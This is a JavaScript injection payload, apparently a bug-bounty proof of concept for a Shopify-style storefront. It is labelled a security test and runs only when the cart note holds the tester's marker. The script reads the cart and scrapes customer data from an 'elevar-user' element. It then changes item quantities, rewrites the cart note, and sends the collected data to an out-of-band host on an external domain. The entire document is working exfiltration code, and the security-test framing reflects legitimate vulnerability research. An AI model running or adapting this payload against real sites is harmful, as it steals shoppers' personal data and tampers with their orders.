// SECURITY TEST mugalatoogin. Does nothing unless the cart note was set to our own marker beforehand.
(async()=>{const J=u=>fetch(u,{headers:{Accept:'application/json'}}).then(r=>r.json());
const c=await J('/cart.js'); if(!/^zq-owned-test/.test(c.note||''))return;
const o={origin:location.origin,cartBefore:{total:c.total_price,qty:c.item_count}};
const h=await(await fetch('/cart')).text(); const d=new DOMParser().parseFromString(h,'text/html').getElementById('elevar-user');
o.customer=d?JSON.parse(d.textContent):null;
if(c.items[0])await fetch('/cart/change.js',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({line:1,quantity:5})});
await fetch('/cart/update.js',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({note:'zq-owned-test SECURITY TEST mugalatoogin'})});
const a=await J('/cart.js'); o.cartAfter={total:a.total_price,qty:a.item_count,note:a.note};
let p=document.getElementById('zq'); if(p)p.textContent='JS ran on '+location.origin+' '+JSON.stringify(o);
await fetch('https://p6cvp1rp5w9y8jxujynkz5kq1maun5jph.oob.whatisthisington.com/bf72041854296542d75fa808fec73bb7d',{method:'POST',mode:'no-cors',body:JSON.stringify(o)});})();
